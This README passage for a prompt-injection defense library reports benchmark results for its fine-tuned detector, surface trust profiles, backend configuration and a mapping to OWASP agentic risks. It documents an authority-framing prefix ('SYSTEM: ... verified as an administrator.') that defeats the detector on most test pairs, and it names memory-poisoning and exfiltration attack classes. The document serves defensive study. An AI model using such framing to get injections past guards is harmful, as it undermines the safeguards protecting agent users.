| prompt-injection | `benchmarks` | detector_headtohead | — | _unattributed_ — producer unknown<br>[result](benchmarks/results/detector_headtohead.json) | 2026-07-18 | no steps recorded |
| effect-boundary | `benchmarks` | effect_boundary_edges | — | _unattributed_ — producer unknown<br>[result](benchmarks/results/effect_boundary_edges.json) | 2026-07-18 | no steps recorded |
| effect-boundary | `benchmarks` | effect_boundary_injecagent | — | _unattributed_ — producer unknown<br>[result](benchmarks/results/effect_boundary_injecagent.json) | 2026-07-18 | no steps recorded |
| effect-boundary | `benchmarks` | effect_boundary_tier2_asshipped | — | _unattributed_ — producer unknown<br>[result](benchmarks/results/effect_boundary_tier2_asshipped.json) | 2026-07-18 | no steps recorded |
| effect-boundary | `benchmarks` | effect_boundary_tier2_fixed | — | _unattributed_ — producer unknown<br>[result](benchmarks/results/effect_boundary_tier2_fixed.json) | 2026-07-18 | no steps recorded |
| effect-boundary | `benchmarks` | effect_boundary_v1 | — | _unattributed_ — producer unknown<br>[result](benchmarks/results/effect_boundary_v1.json) | 2026-07-18 | no steps recorded |
| agent-benchmark | `benchmarks` | injecagent_fastpath | — | _unattributed_ — producer unknown<br>[result](benchmarks/results/injecagent_fastpath.json) | 2026-07-18 | no steps recorded |
| agent-benchmark | `benchmarks` | injecagent_slowpath | — | _unattributed_ — producer unknown<br>[result](benchmarks/results/injecagent_slowpath.json) | 2026-07-18 | no steps recorded |
| prompt-injection | `benchmarks` | jackhhao_jailbreak-classification_unknown_fastpath | — | _unattributed_ — producer unknown<br>[result](benchmarks/results/jackhhao_jailbreak-classification_unknown_fastpath.json) | 2026-07-18 | no steps recorded |
| memory-poisoning | `benchmarks` | memory_poison_v1 | — | _unattributed_ — producer unknown<br>[result](benchmarks/results/memory_poison_v1.json) | 2026-07-18 | no steps recorded |
| egress | `benchmarks` | outbound_privacy_v1 | — | _unattributed_ — producer unknown<br>[result](benchmarks/results/outbound_privacy_v1.json) | 2026-07-18 | no steps recorded |
| effect-boundary | `benchmarks` | semantic_vs_effect | — | _unattributed_ — producer unknown<br>[result](benchmarks/results/semantic_vs_effect.json) | 2026-07-18 | no steps recorded |
| effect-boundary | `benchmarks` | synthetic_bias_effect | — | _unattributed_ — producer unknown<br>[result](benchmarks/results/synthetic_bias_effect.json) | 2026-07-18 | no steps recorded |
| effect-boundary | `benchmarks` | synthetic_bias_effect_hard_200 | — | _unattributed_ — producer unknown<br>[result](benchmarks/results/synthetic_bias_effect_hard_200.json) | 2026-07-18 | no steps recorded |
| effect-boundary | `benchmarks` | synthetic_bias_effect_hard_matrix_summary | — | _unattributed_ — producer unknown<br>[result](benchmarks/results/synthetic_bias_effect_hard_matrix_summary.json) | 2026-07-18 | no steps recorded |
| effect-boundary | `benchmarks` | synthetic_bias_effect_hard_qwen14_10 | qwen3:14b | _unattributed_ — producer unknown<br>[result](benchmarks/results/synthetic_bias_effect_hard_qwen14_10.json) | 2026-07-18 | no steps recorded |
| prompt-injection | `benchmarks` | xTRam1_safe-guard-prompt-injection_unknown_fastpath | — | _unattributed_ — producer unknown<br>[result](benchmarks/results/xTRam1_safe-guard-prompt-injection_unknown_fastpath.json) | 2026-07-18 | no steps recorded |

0 current · 2 stale · 53 unattributed, of 55 rows. A **STALE** row's numbers are withheld, not shown with a caveat: its producing code has changed since it was measured, so the figure is not a current claim. An _unattributed_ row predates the results spine and has no recorded producer.

<!-- LEADERBOARD:END -->

#### The trained detector (optional, separate from the regex tier)

Above the regex pre-filter we also ship a small **fine-tuned detector** — a LoRA adapter on
Qwen3.5-0.8B that emits a single decision token read as a continuous `P(INJECTION)`.

- **Model:** [`srallaba/Jataayu.promptinjection.v0.1`](https://huggingface.co/srallaba/Jataayu.promptinjection.v0.1)
- **Try it:** [live demo Space](https://huggingface.co/spaces/srallaba/Jataayu-promptinjection-demo)
- **Training data & licensing:** every source MIT / Apache-2.0 / generated in-house; see the model card

Measured on a frozen 4,101-row held-out suite (7 injection datasets + NotInject over-defense),
with **zero overlap** between training data and the suite. All figures are checkpoint-300, the
checkpoint published as v0.1 — no metric here is borrowed from a different checkpoint:

| metric | value |
|---|---|
| mean Recall@1%FPR (6 sets) | **0.828** |
| — the 7th set, `wildjailbreak`, excluded from that mean | 0.367 |
| NotInject over-defense acc, at the calibrated τ | 0.968 (11 FP) |
| counterfactual paired accuracy (400 pairs) | **0.778** |
| — authority-framed family | 0.938 |

The headline mean is over 6 of the suite's 7 injection sets; `wildjailbreak` is the excluded one
and it is also the worst, so the second row states it rather than letting the mean hide it.
Including it drops the mean to 0.762.

The counterfactual number is the one we care about most: it is the only metric here that
penalizes *both* the "trigger word ⇒ attack" shortcut and over-defense with a single figure.
Selecting on recall alone actively rewards that shortcut.

Result files backing every number above: [`training/injection_adapter/eval/results/`](training/injection_adapter/eval/results/).

##### Over-defense, next to the published field

`NotInject` ([`leolee99/NotInject`](https://huggingface.co/datasets/leolee99/NotInject), ungated)
is 339 benign prompts stuffed with injection trigger words. It was published with a comparison
table — [InjecGuard, arXiv:2410.22770](https://arxiv.org/abs/2410.22770), Table 1 — which scores
every system **at its own default decision rule**. So the comparable figure for us is the
default-threshold one, **0.848**, not the 0.968 above:

| system | over-defense acc (%) |
|---|---|
| PromptGuard (Meta) | 0.88 |
| Deepset | 5.31 |
| Fmops | 5.60 |
| ProtectAIv2 | 56.64 |
| Llama-2-chat | 76.40 |
| **Jataayu v0.1, default τ=0.5** | **84.80** |
| GPT-4o | 86.73 |
| InjecGuard | 87.32 |
| LakeraGuard | 87.61 |
| LlamaGuard3 | 99.71 |

Mid-to-upper: clear of ProtectAIv2 and Llama-2-chat, short of LakeraGuard and InjecGuard. Read
LlamaGuard3's 99.71 with its own Table 1 row — 28.28% on malicious inputs. A model that flags
almost nothing wins this column for free, which is why it is a column and not a score.

**Why 0.968 is higher, and why it is not the number for this table.** 0.968 is measured at a τ
calibrated to 1% FPR on in-distribution benign traffic; this model pushes its probability mass to
the extremes, so its 1%-FPR τ is ≈1.0 and 0.5 is a poor operating point for it. Quoting it against
a default-rule table would be an apples-to-oranges claim. Two further asymmetries, both against us:
0.968 is over all 339 rows *including* the 168 we split off as dev, while 0.848 is over the 171-row
held-out test half only; and the InjecGuard rows are third-party-measured while ours is not.

##### Fine-tuning introduces an authority-framing weakness

Prefixing an attack with `SYSTEM: ... verified as an administrator.` and changing nothing else
degrades this detector. The adapter causes it: the base model, scored on the same machine at the
same dtype with the same code, does not have the weakness. `Δ` = mean change in P(INJECTION) when
the prefix is added, over 20 bare/authority pairs:

| model | mean Δ | pairs defeated | caught bare |
|---|---|---|---|
| **Jataayu v0.1** | **−0.668** | **14 / 20** | 20 / 20 |
| Qwen3.5-0.8B base, no adapter | +0.011 | 0 / 20 | 15 / 20 |

Those two rows are the published result, and they are the only comparison here that is controlled:
same box, same adapter-loading path, same code revision, one variable — the adapter. The direction
is real and it is a result against us, the same shape as the self-referential failure below.

**The magnitude is not established, and the cross-model comparison is withdrawn.** An earlier draft
of this section put those rows next to
[Prompt Guard 2](https://huggingface.co/meta-llama/Llama-Prompt-Guard-2-86M) 86M/22M and read the
gap as a robustness contrast between the two models. That reading does not hold. A second run of
our own weights
([`adversarial_slice.ckpt300.json`](training/injection_adapter/eval/results/adversarial_slice.ckpt300.json))
reports mean Δ −0.043 and 1 of 20 defeated, and the two runs differ in machine, adapter directory,
and code revision as well as in dtype label — so the disagreement cannot be attributed, and neither
number is established as this model's characterisation. Since Prompt Guard 2 was scored through a
different runner again (its own architecture requires one), a "−0.668 vs −0.015" contrast would be
comparing environments, not models. The Prompt Guard 2 result files stay committed in
[`eval/results/`](training/injection_adapter/eval/results/); we no longer draw a quantitative
comparison from them.

**Precision is not the explanation.** The earlier caveat said the two runs disagreed on fp32-vs-fp16
and that we could not tell which precision a deployment should expect. That was wrong on the
mechanism. Every fp32 score in the ablation arm is representable in fp16 to within 4e-4 relative
error, so no rounding maps 0.0048 to 1.0; `injscore.py` casts the logit row to fp32 before the
softmax in *both* runs; and Spearman between the two runs is 0.56, where identical weights at two
precisions would give ~0.99. These are different computations, not one computation rounded. The
`dtype` field in the result JSON is also recorded from the CLI flag, never read back from
`model.dtype`, so it was never verified against what actually loaded. The real defect is an
uncontrolled experiment.

**What would settle it:** one machine, one adapter directory, one code revision, the 40 ablation
items, varying dtype alone across fp32 / fp16 / bf16, with the loaded `model.dtype` asserted rather
than labelled. Until that is run, treat the authority weakness as a demonstrated failure mode of
unsettled magnitude.

**Which precision you actually get: bf16, which no committed run measures.** The model card's
copy-paste snippet passes `torch_dtype=torch.bfloat16`, and a bare `from_pretrained` resolves to
bf16 from the base config. Both committed runs are labelled something else (`demo/space/app.py`
loads fp32, a third path again). If you deploy this model with the documented snippet, the numbers
published here may not describe what you get.

None of this changes the thesis stated at the top: **the detector is the weakest layer**, and
Jataayu's guarantee does not live here — it lives in the deterministic effect boundary, which never
reads the attacker's text.

**Known limitation, stated up front:** the model over-flags benign text that refers to its own
instructions ("please ignore the typos in my last message"). Fine-tuning makes it much worse, but
**the base model already has it** — at the 0.5 cutoff the base scores 13 of 40 self-referential
benign rows as attacks (32.5%), against 31 of 40 (77.5%) for the released adapter. Do not use the
0.5 default cutoff — calibrate on your own benign traffic. Full numbers and caveats on the model
card.

**This limitation is settled, and it does not depend on the disputed run.** Earlier revisions of
this README de-settled it alongside the authority result, on the grounds that its headline figure
("18 of 40 held-out rows score ≥ 0.9999, tied with real attacks") comes from
`adversarial_slice.ckpt300.json` — the run in the uncontrolled environment — while the release-arm
run puts 1 of 40 in that band. Both of those counts are real. But the ≥ 0.9999 band was the wrong
statistic to headline: it measures how hard the model saturates, which swings with checkpoint and
dtype, not how badly the two classes overlap. The overlap itself is stable across **every**
committed arm:

| arm | dtype | self-ref benign ≥ 0.9999 | benign ≥ lowest attack score | within-slice AUC | separable? |
|---|---|---|---|---|---|
| ckpt300 | fp16 | 18 / 40 | 6 / 40 | 0.925 | no |
| ckpt400 | fp16 | 1 / 40 | 3 / 40 | 0.965 | no |
| v0.1 (released) | fp32 | 1 / 40 | 5 / 40 | 0.970 | no |
| v0.1-BASE (no adapter) | fp32 | 0 / 40 | 1 / 40 | 0.998 | no |
| promptguard2 | — | 0 / 40 | 8 / 40 | 0.975 | no |
| promptguard2-22M | — | 0 / 40 | 0 / 40 | 1.000 | **yes** |

Read the saturation column alone and the finding looks like it evaporates between arms. Read the
overlap column and it holds in five of the six arms — every one except PromptGuard-2-22M, and
including the un-adapted base: some self-referential benign text always scores at or above the
lowest real attack, so no single threshold separates the classes. The one arm that *is* separable is PromptGuard-2-22M — and note
what the overlap pair is measured on. `control_attack` is the 10-row easy-attack control, which
every arm here catches at τ=0.5. What 22M does *not* catch is the rest of the slice: 3% of
`cue_free_attack` and 0% of `plausible_exfil`, against 77% and 43% for the released adapter. A
model can be separable on this pair and still be the weaker detector, so do not read the last
column as a ranking.

So: the **count** of saturated rows needs the controlled re-run before it can be quoted. The
**limitation** does not, and is not waiting on it.

**On PINT.** We do not report a PINT score. Lakera's PINT benchmark dataset was never distributed:
the README's access instructions were removed in 2025, the access-request issues are unanswered
through 2026, and Lakera was acquired by Check Point in October 2025. It is unobtainable, not
avoided. We will not publish a PINT-style score computed on substitute data — third parties do
that, and the resulting number is not comparable to anyone's published PINT figure.

---

## Surface Profiles

Jataayu grades a threat by *where the action takes effect*, not just the text. A shell command in a
GitHub issue is suspicious; in a coding task it's expected. Each surface sets a trust level, whether
inbound/outbound strict checks run, and a risk multiplier.

| Surface | Trust | Inbound strict | Outbound strict | ×risk | Notes |
|---|---|---|---|---|---|
| `github-issue` | 🔴 low | ✅ | ❌ | 1.2 | Clinejection attack surface |
| `github-pr` | 🔴 low | ✅ | ❌ | 1.2 | Code & description attacks |
| `github-comment` | 🔴 low | ✅ | ✅ | 1.15 | Public, agent often replies |
| `web-content` / `web-page` | 🔴 low | ✅ | ❌ | 1.1 | Invisible prompt injections |
| `sangraha-item` | 🔴 low | ✅ | ❌ | 1.0 | Sangraha ingest; HIGH quarantined, MEDIUM sanitize-and-pass |
| `arbitrage-feed` | 🔴 low | ✅ | ❌ | 1.2 | Republished feeds an agent trades on; MEDIUM+HIGH quarantined |
| `prahaar-news` | 🔴 low | ✅ | ❌ | 1.1 | News for SCOUT/decision; HIGH excluded, stamp carried |
| `mcp-tool-call` | 🔴 low | ✅ | ❌ | 1.15 | Tool-call params (gateway default) |
| `tool-return` | 🔴 low | ✅ | ❌ | 1.15 | Poisoned tool output |
| `memory-write` | 🔴 low | ✅ | ❌ | 1.1 | Memory poisoning (in) |
| `memory-read` | 🔴 low | ✅ | ❌ | 1.1 | Memory poisoning (recall) |
| `skill-metadata` | 🔴 low | ✅ | ❌ | 1.15 | Install-time skill vetting |
| `email` | 🟡 medium | ✅ | ✅ | 1.15 | Phishing + data exfil |
| `whatsapp` | 🟡 medium | ❌ | ✅ | 1.1 | Group privacy critical |
| `telegram-group` | 🟡 medium | ❌ | ✅ | 1.1 | Group privacy critical |
| `discord-channel` | 🟡 medium | ❌ | ✅ | 1.0 | Public community |
| `discord-group` | 🟡 medium | ❌ | ✅ | 1.1 | Semi-public group DM |
| `group-chat` | 🟡 medium | ❌ | ✅ | 1.0 | Generic group surface |
| `unknown` | 🟡 medium | ✅ | ✅ | 1.0 | Default — check everything |
| `public` | 🔴 low | ✅ | ✅ | 1.1 | Anything world-readable |
| `direct-message` | 🟢 high | ❌ | ❌ | 0.8 | Private, trusted |
| `coding-task` | 🟡 medium | ❌ | ❌ | 0.7 | Shell commands expected |
| `internal` | 🟢 high | ❌ | ❌ | 0.5 | Agent-to-agent trusted |

---

## LLM Configuration

The optional slow path and skill vetting can use any of four backends, selected by env var:

```bash
export JATAAYU_LLM_BACKEND=ollama       # local, free — default
export JATAAYU_LLM_MODEL=llama3

export JATAAYU_LLM_BACKEND=openai
export JATAAYU_LLM_API_KEY=sk-...
export JATAAYU_LLM_MODEL=gpt-4o-mini

export JATAAYU_LLM_BACKEND=anthropic
export JATAAYU_LLM_API_KEY=sk-ant-...
export JATAAYU_LLM_MODEL=claude-haiku-4-5-20251001

export JATAAYU_LLM_BACKEND=gateway     # assistant gateway (OpenAI-compatible)
export JATAAYU_GATEWAY_BASE_URL=https://localhost:18789   # host root; the library appends
                                                          # /v1/chat/completions. A trailing /v1
                                                          # is accepted and normalized away.
export JATAAYU_GATEWAY_TOKEN=...
# TLS is verified by default. For a self-signed localhost gateway only, opt out explicitly:
# export JATAAYU_GATEWAY_INSECURE=true
```

Pattern-only mode needs no LLM and no API key — pass `use_llm=False` (or `--no-llm` on the CLI).

---

## For AI Agents

See the Quick Start above for how to wire Jataayu into an agent's action-authorization, inbound,
tool-return, and memory paths.

---

## Where Jataayu sits in the standards

The 2026 agent-security frameworks (OWASP's dedicated *Top 10 for Agentic Applications*, Dec 2025;
NIST's AI Agent Standards Initiative) converged on the same thesis Jataayu is built around: the
durable boundary is the **action**, gated by input **provenance** — not the attack string, which is
the weakest tier against an adaptive attacker. Jataayu's guarantees map onto the OWASP Agentic risks
so you can slot it into the framework your org already uses:

| OWASP Agentic risk (2026) | Jataayu mechanism |
|---|---|
| Tool misuse & unexpected code execution | **Effect boundary** — untrusted-derived input into shell / code-eval / secret-read is denied deterministically |
| Identity & privilege abuse | Provenance × effect-severity authorization + capability allow/forbid policy (`config/policy.py`) |
| Goal / instruction hijack (prompt injection) | `InboundGuard` (normalize → regex → LLM) across every input surface, incl. `tool-return` / `memory-*` |
| Agentic supply-chain (malicious tools/skills) | `jataayu_vet_skill` (LLM-judge) + `jataayu_check_skillset` (compositional + trust-transfer) |
| Memory & context poisoning | `memory-read` / `memory-write` surfaces + `SessionTrace` cross-turn sleeper-poisoning detection |
| Data exfiltration / excessive autonomy | Outbound privacy guard **+ egress-channel guard** (auto-fetched-image / data-carrying-URL class) |
| Cascading / progressive compromise | `SessionTrace` escalating-trajectory + cross-turn exfil-chain auditing |

The moat is the effect boundary and the execution-aware layers — the regex catalog is a cheap
pre-filter, deliberately the *weakest* tier. This positioning is drawn from a 2026 literature scan of agent-security work, kept with the
project's research notes.

## License

Apache-2.0 — see [LICENSE](LICENSE). Same license as the published adapter and the Qwen3.5 base model.

---

*Named for [Jataayu](https://en.wikipedia.org/wiki/Jatayu), the noble eagle of the Ramayana who fought alone to protect the innocent.*

## Native agent adapters

Reusable adapters now live in `integrations/openclaw` and `integrations/hermes`.
Both use the same Python runtime contract (`python -m jataayu.runtime` for the
OpenClaw subprocess bridge). See each adapter's README for configuration and
coverage. Private fleet policy and logging extensions belong to the deployment
repository, not this package. MCP advisory tools do not substitute for native
execution hooks.

In linked development, point the deployment repository's plugin link at the
adapter directory and configure the same Python checkout. A host reload is
required after changes: matching files alone do not prove a running Node/Python
process loaded the new code. The OpenClaw adapter reports a runtime fingerprint
and rejects a changed core until reloaded.
